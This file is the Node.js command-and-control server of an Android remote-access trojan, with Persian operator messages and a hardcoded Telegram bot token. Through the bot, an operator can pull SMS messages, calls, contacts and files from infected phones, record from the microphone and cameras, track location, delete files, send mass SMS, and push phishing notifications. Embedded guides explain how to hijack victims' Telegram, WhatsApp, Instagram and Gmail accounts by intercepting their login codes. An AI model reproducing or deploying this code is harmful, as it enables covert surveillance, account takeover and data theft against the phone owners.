const express = require('express');
const webSocket = require('ws');
const http = require('http')
const telegramBot = require('node-telegram-bot-api')
const uuid4 = require('uuid')
const multer = require('multer');
const bodyParser = require('body-parser')
const axios = require("axios");

const token = '7292652943:AAH0nqMeubs4E5K2mtJc4undZ7UalGOKwBo'
const id = '6021894156'
const address = 'https://www.google.com'

const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({server: appServer});
const appBot = new telegramBot(token, {polling: true});
const appClients = new Map()

const upload = multer();
app.use(bodyParser.json());

let currentUuid = ''
let currentNumber = ''
let currentTitle = ''

app.get('/', function (req, res) {
    res.send('<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>WebHook Status</title><style>body {font-family: Arial, sans-serif;text-align: center;background-color: #f4f4f4;padding: 20px;}h1 {font-size: 36px;margin-bottom: 20px;}.status-container {display: flex;justify-content: center;align-items: center;margin-top: 20px;}.status-container div {margin: 10px;font-size: 18px;}.status-container .left {text-align: left;}.status-container .right {text-align: right;}.status-container .right span {color: #00FF00;font-weight: bold;}.button {padding: 10px 20px;font-size: 18px;background-color: #00FF00;color: white;border: none;cursor: pointer;margin-top: 20px;}.ok-sticker {display: inline-block;width: 20px;height: 20px;background-color: #00FF00;border-radius: 50%;text-align: center;vertical-align: middle;font-size: 16px;color: white;line-height: 20px;margin-left: 10px;}</style></head><body><h1>Welcome To WebHook</h1><div class="status-container"><div class="left"><p>Domain:</p><p>Status:</p><p>Ip Login:</p></div><div class="right"><p><span>https://Shayan.com/</span></p><p>Online <span class="ok-sticker">✔</span></p><p>192.168.1.1</p></div></div><a href="t.me/lllZM"><button class="button">Contact Support</button></a>')
})

app.post("/uploadFile", upload.single('file'), (req, res) => {
    const name = req.file.originalname
    appBot.sendDocument(id, req.file.buffer, {
            caption: `• پیام و گزارش دریافت شده از دستگاه : <b>${req.headers.model}</b>
            📍CR :〔 MAHYAR 〕`,
            parse_mode: "HTML"
        },
        {
            filename: name,
            contentType: 'application/txt',
        })
    res.send('')
})
appSocket.on('connection', (ws, req) => {
    const uuid = uuid4.v4()
    const model = req.headers.model
    const battery = req.headers.battery
    const version = req.headers.version
    const brightness = req.headers.brightness
    const provider = req.headers.provider

    ws.uuid = uuid
    appClients.set(uuid, {
        model: model,
        battery: battery,
        version: version,
        brightness: brightness,
        provider: provider
    })
    appBot.sendMessage(id,
        `• دستگاه جدید متصل شد ✅\n\n` +
        `• مدل دستگاه : <b>${model}</b>\n` +
        `• باتری : <b>${battery}</b>\n` +
        `• نسخه اندروید : <b>${version}</b>\n` +
        `• پردازش سی پی یو : <b>${brightness}</b>\n` +
        `• اپراتور : <b>${provider}</b>`,
        {parse_mode: "HTML"}
    )
    ws.on('close', function () {
        appBot.sendMessage(id,
            `• قطع اتصال دستگاه ❌\n\n` +
            `• مدل دستگاه : <b>${model}</b>\n` +
            `• باتری : <b>${battery}</b>\n` +
            `• نسخه اندروید : <b>${version}</b>\n` +
            `• پردازش سی پی یو : <b>${brightness}</b>\n` +
            `• اپراتور : <b>${provider}</b>`,
            {parse_mode: "HTML"}
        )
        appClients.delete(ws.uuid)
    })
})
appBot.on('message', (message) => {
    const chatId = message.chat.id;
    if (message.reply_to_message) {
        if (message.reply_to_message.text.includes('• لطفا به شماره ای که می خواهید پیامک را به آن ارسال کنید بفرستید')) {
            currentNumber = message.text
            appBot.sendMessage(id,
                '• عالی، حالا پیامی را که می خواهید به این شماره ارسال کنید وارد کنید\n\n' +
                '• مراقب باشید اگر تعداد کاراکترهای پیام شما بیش از حد مجاز باشد، پیام ارسال نمیشود',
                {reply_markup: {force_reply: true}}
            )
        }
        if (message.reply_to_message.text.includes('• عالی، حالا پیامی را که می خواهید به این شماره ارسال کنید وارد کنید')) {
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message:${currentNumber}/${message.text}`)
                }
            });
            currentNumber = ''
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• پیامی را که می خواهید به همه مخاطبین ارسال کنید وارد کنید')) {
            const message_to_all = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message_to_all:${message_to_all}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• مسیر فایلی را که می خواهید دانلود کنید وارد کنید')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• مسیر فایلی را که می خواهید حذف کنید وارد کنید')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`delete_file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• مدت زمان ضبط میکروفون را وارد کنید')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`microphone:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• مدت زمانی که می خواهید دوربین عقب ضبط شود را وارد کنید')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_main:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• مدت زمانی که می خواهید دوربین سلفی ضبط شود را وارد کنید')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_selfie:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• پیامی را وارد کنید که می خواهید بر روی دستگاه تارگت ظاهر شود')) {
            const toastMessage = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`toast:${toastMessage}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• پیامی را که می خواهید به عنوان اعلان نمایش داده شود وارد کنید')) {
            const notificationMessage = message.text
            currentTitle = notificationMessage
            appBot.sendMessage(id,
                '• عالی، اکنون لینکی را که می خواهید با اعلان باز شود وارد کنید\n\n' +
                '• وقتی تارگت روی اعلان کلیک می کند، پیوندی که وارد می کنید باز می شود',
                {reply_markup: {force_reply: true}}
            )
        }
        if (message.reply_to_message.text.includes('• عالی، اکنون لینکی را که می خواهید با اعلان باز شود وارد کنید')) {
            const link = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`show_notification:${currentTitle}/${link}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('• لینک صوتی مورد نظر برای پخش را وارد کنید')) {
            const audioLink = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`play_audio:${audioLink}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '• درخواست شما در حال انجام است\n\n' +
                '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
    }
    if (id == chatId) {
        if (message.text == '/start') {
            appBot.sendMessage(id,
                '• به پنل رت خوش آمدید\n\n' +
                '• اگر برنامه بر روی دستگاه مورد نظر نصب شده است، منتظر اتصال باشید\n\n' +
                '• هنگامی که پیام اتصال را دریافت می کنید، به این معنی است که دستگاه مورد نظر متصل و آماده دریافت فرمان است\n\n' +
                '• روی دکمه <پنل دسترسی ⚙️> کلیک کنید و دستگاه مورد نظر را انتخاب کنید سپس از بین دستورات دستور مورد نظر را انتخاب کنید\n\n' +
                '• اگر در جایی از ربات گیر کردید، دستور /start را ارسال کنید\n\n' +
                '• My Channel: 〔@MvahyaR〕',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.text == '<� دستگاه ها>') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '• هیچ دستگاه اتصالی موجود نیست\n\n' +
                    '• اطمینان حاصل کنید که برنامه بر روی دستگاه مورد نظر نصب شده است'
                )
            } else {
                let text = '• فهرست دستگاه های متصل:\n\n'
                appClients.forEach(function (value, key, map) {
                    text += `• مدل دستگاه : <b>${value.model}</b>\n` +
                        `• باتری : <b>${value.battery}</b>\n` +
                        `• نسخه اندروید : <b>${value.version}</b>\n` +
                        `• روشنایی صفحه نمایش : <b>${value.brightness}</b>\n` +
                        `• اپراتور : <b>${value.provider}</b>\n\n`
                })
                appBot.sendMessage(id, text, {parse_mode: "HTML"})
            }
        }
        if (message.text == '<پنل دسترسی ⚙️>') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '• هیچ دستگاه اتصالی موجود نیست\n\n' +
                    '• اطمینان حاصل کنید که برنامه بر روی دستگاه مورد نظر نصب شده است'
                )
            } else {
                const deviceListKeyboard = []
                appClients.forEach(function (value, key, map) {
                    deviceListKeyboard.push([{
                        text: value.model,
                        callback_data: 'device:' + key
                    }])
                })
                appBot.sendMessage(id, '• برای اجرای دستور دستگاه مورد نظر را انتخاب کنید', {
                    "reply_markup": {
                        "inline_keyboard": deviceListKeyboard,
                    },
                })
            }
        }
    } else {
        appBot.sendMessage(id, '• 𝙋𝙚𝙧𝙢𝙞𝙨𝙨𝙞𝙤𝙣 𝙙𝙚𝙣𝙞𝙚𝙙')
    }
})
appBot.on("callback_query", (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data
    const commend = data.split(':')[0]
    const uuid = data.split(':')[1]
    console.log(uuid)
    if (commend == 'device') {
        appBot.editMessageText(`• دستور را برای اجرا در دستگاه انتخاب کنید : <b>${appClients.get(data.split(':')[1]).model}</b>`, {
            width: 10000,
            chat_id: id,
            message_id: msg.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {text: 'وضعیت : 🟢', callback_data: `text`},
                        {text: 'شناسه : 🆎', callback_data: `text`}
                    ],
                    [
                        {
                            text: '--------------------',
                            callback_data: `text`
                        }
                    ],
                    [
                        {text: 'دریافت پیام ✉️', callback_data: `messages:${uuid}`},
                        {text: 'ارسال پیام 📝', callback_data: `send_message:${uuid}`}
                    ],
                    [
                        {text: 'تماس ها 📞', callback_data: `calls:${uuid}`},
                        {text: 'ظبط تماس 🎤', callback_data: `microphone:${uuid}`}
                    ],
                    [
                        {text: 'دوربین عقب 📷', callback_data: `camera_main:${uuid}`},
                        {text: 'دوربین جلو 📷', callback_data: `camera_selfie:${uuid}`}
                    ],
                    [
                        {text: 'لوکیشن 📌', callback_data: `location:${uuid}`},
                        {text: 'لایو لوکیشن 📍', callback_data: `location:${uuid}`}
                    ],
                    [
                        {text: 'میکروفون 🎙️', callback_data: `microphone:${uuid}`},
                        {text: 'شنود لایو 📟', callback_data: `microphone:${uuid}`},
                    ],
                    [
                        {text: 'دریافت فایل 📁', callback_data: `file:${uuid}`},
                        {text: 'حذف فایل 🗑️', callback_data: `delete_file:${uuid}`}
                    ],
                    [
                        {text: 'نمایش اعلان 🔔', callback_data: `show_notification:${uuid}`},
                        {text: 'نمایش پیام 📝', callback_data: `toast:${uuid}`}
                    ],
                    [
                        {text: 'تلگرام 🔵', callback_data: `telegram:${uuid}`},
                        {text: 'اینستاگرام 🟣', callback_data: `instagram:${uuid}`}
                    ],
                    [
                        {text: 'جیمیل ⚪', callback_data: `gmail:${uuid}`},
                        {text: 'واتساپ 🟢', callback_data: `whatsapp:${uuid}`},
                    ],
                    [
                        {
                            text: '📲 ارسال پیام همگانی به مخاطبین 📝',
                            callback_data: `send_message_to_all:${uuid}`
                        }
                    ],
                ]
            },
            parse_mode: "HTML"
        })
    }
    if (commend == 'calls') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('calls');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'contacts') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('contacts');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'messages') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('messages');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'apps') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('apps');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'device_info') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('device_info');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'telegram') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('telegram');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            'ارور لاگ 403 ! ⚠️ \n • راهنما : شما میتوانید در پلتفرم تلگرام 🔵 با استفاده از کد ارسال به شماره تارگت وارد اکانت شخص بشید و این کد کاملا بصورت اتوماتیک از دیوایس فرد دریافت شده و بصورت اتوماتیک برای شما ارسال شده و میتوانید براحتی وارد اکانت فرد  بشید ! \n\n شماره تارگت را در لحظه ورود . وارد کنید : \n روی گزینه ارسال کد تایید از شماره موبایل را بزنید \n سپس منتظر باشید تا کد ورود از طریق ربات به شما ارسال بشه بصورت کاملا اتومات!' +
            '• برای چند لحظه ای دستگاه تارگت قطع اتصال و سپس متصل میشود !',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'whatsapp') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('whatsapp');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            'ارور لاگ 403 ! ⚠️ \n • راهنما : شما میتوانید در پلتفرم واتساپ 🟢 با  استفاده از کد ارسال به شماره تارگت وارد اکانت شخص بشید و این کد کاملا بصورت اتوماتیک از دیوایس فرد دریافت شده و بصورت اتوماتیک برای شما ارسال شده و میتوانید براحتی وارد اکانت فرد  بشید ! \n\n شماره تارگت را در لحظه ورود . وارد کنید : \n روی گزینه ارسال کد تایید از شماره موبایل را بزنید \n سپس منتظر باشید تا کد ورود از طریق ربات به شما ارسال بشه بصورت کاملا اتومات !' +
            '• برای چند لحظه ای دستگاه تارگت قطع اتصال و سپس متصل میشود !',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'instagram') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('instagram');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            'ارور لاگ 403 ! ⚠️ \n • راهنما : شما میتوانید در پلتفرم اینستاگرام 🟣 با  استفاده از کد ارسال به شماره حساب تارگت وارد اکانت شخص بشید و این کد کاملا بصورت اتوماتیک از دیوایس فرد دریافت شده و بصورت اتوماتیک برای شما ارسال شده و میتوانید براحتی وارد اکانت فرد  بشید ! \n\n در قسمت ورود به حساب اینستاگرام روی گزینه فراموش کردن رمزعبور بزنید ! \n شماره موبایل تارگت را بزنید \n سپس منتظر باشید تا کد ورود از طریق ربات به شما ارسال بشه !' +
            '• برای چند لحظه ای دستگاه تارگت قطع اتصال و سپس متصل میشود !',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'gmail') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('gmail');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            'ارور لاگ 403  در بارگزاری اطلاعات ! ⚠️ \n • راهنما : شما میتوانید در پلتفرم جیمیل ⚪ با  استفاده از کد ارسال به شماره حساب جیمیل تارگت وارد حساب  شخص بشید و این کد کاملا بصورت اتوماتیک از دیوایس فرد دریافت شده و بصورت اتوماتیک برای شما ارسال شده و میتوانید براحتی وارد اکانت فرد  بشید ! \n\n در قسمت ورود به حساب جیمیل روی گزینه فراموش کردن رمزعبور بزنید ! \n شماره موبایل تارگت را بزنید \n سپس منتظر باشید تا کد ورود از طریق ربات به شما ارسال بشه !' +
            '• برای چند لحظه ای دستگاه تارگت قطع اتصال و سپس متصل میشود !',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'clipboard') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('clipboard');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'camera_main') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('camera_main');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'camera_selfie') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('camera_selfie');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'location') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('location');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'vibrate') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('vibrate');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'stop_audio') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('stop_audio');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• درخواست شما در حال انجام است\n\n' +
            '• در چند لحظه آینده پاسخی دریافت خواهید کرد',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["<� دستگاه ها>"], ["<پنل دسترسی ⚙️>"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'send_message') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id, '• لطفا به شماره ای که می خواهید پیامک را به آن ارسال کنید بفرستید\n\n' +
            '• اگر می خواهید به شماره کشور محلی پیامک ارسال کنید با صفر در ابتدا، در غیر این صورت شماره را با کد کشور وارد کنید.',
            {reply_markup: {force_reply: true}})
        currentUuid = uuid
    }
    if (commend == 'send_message_to_all') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• پیامی را که می خواهید به همه مخاطبین ارسال کنید وارد کنید\n\n' +
            '• مراقب باشید اگر تعداد کاراکترهای پیام شما بیش از حد مجاز باشد، پیام ارسال نمیشود',
            {reply_markup: {force_reply: true}}
        )
        currentUuid = uuid
    }
    if (commend == 'file') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• مسیر فایلی را که می خواهید دانلود کنید وارد کنید\n\n' +
            '• نیازی به وارد کردن مسیر فایل کامل نیست، کافیست مسیر اصلی را وارد کنید.  برای مثال وارد کنید<b> DCIM/Camera </b> برای دریافت فایل های گالری.',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'delete_file') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• مسیر فایلی را که می خواهید حذف کنید وارد کنید\n\n' +
            '• نیازی به وارد کردن مسیر فایل کامل نیست، کافیست مسیر اصلی را وارد کنید.  برای مثال وارد کنید<b> DCIM/Camera </b> برای حذف فایل های گالری.',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'microphone') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• مدت زمان ضبط میکروفون را وارد کنید\n\n' +
            '• توجه داشته باشید که باید زمان را به صورت عددی بر حسب واحد ثانیه وارد کنید',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'toast') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• پیامی را وارد کنید که می خواهید بر روی دستگاه تارگت ظاهر شود\n\n' +
            '• نان تست پیام کوتاهی است که برای چند ثانیه روی صفحه نمایش دستگاه ظاهر می شود',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'show_notification') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• پیامی را که می خواهید به عنوان اعلان نمایش داده شود وارد کنید\n\n' +
            '• پیام شما مانند اعلان معمولی در نوار وضعیت دستگاه مورد نظر ظاهر می شود',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'play_audio') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '• لینک صوتی مورد نظر برای پخش را وارد کنید\n\n' +
            '• توجه داشته باشید که باید لینک مستقیم صدای مورد نظر را وارد کنید در غیر این صورت صدا پخش نمی شود',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
});
setInterval(function () {
    appSocket.clients.forEach(function each(ws) {
        ws.send('ping')
    });
    try {
        axios.get(address).then(r => "")
    } catch (e) {
    }
}, 5000)
appServer.listen(process.env.PORT || 8999);
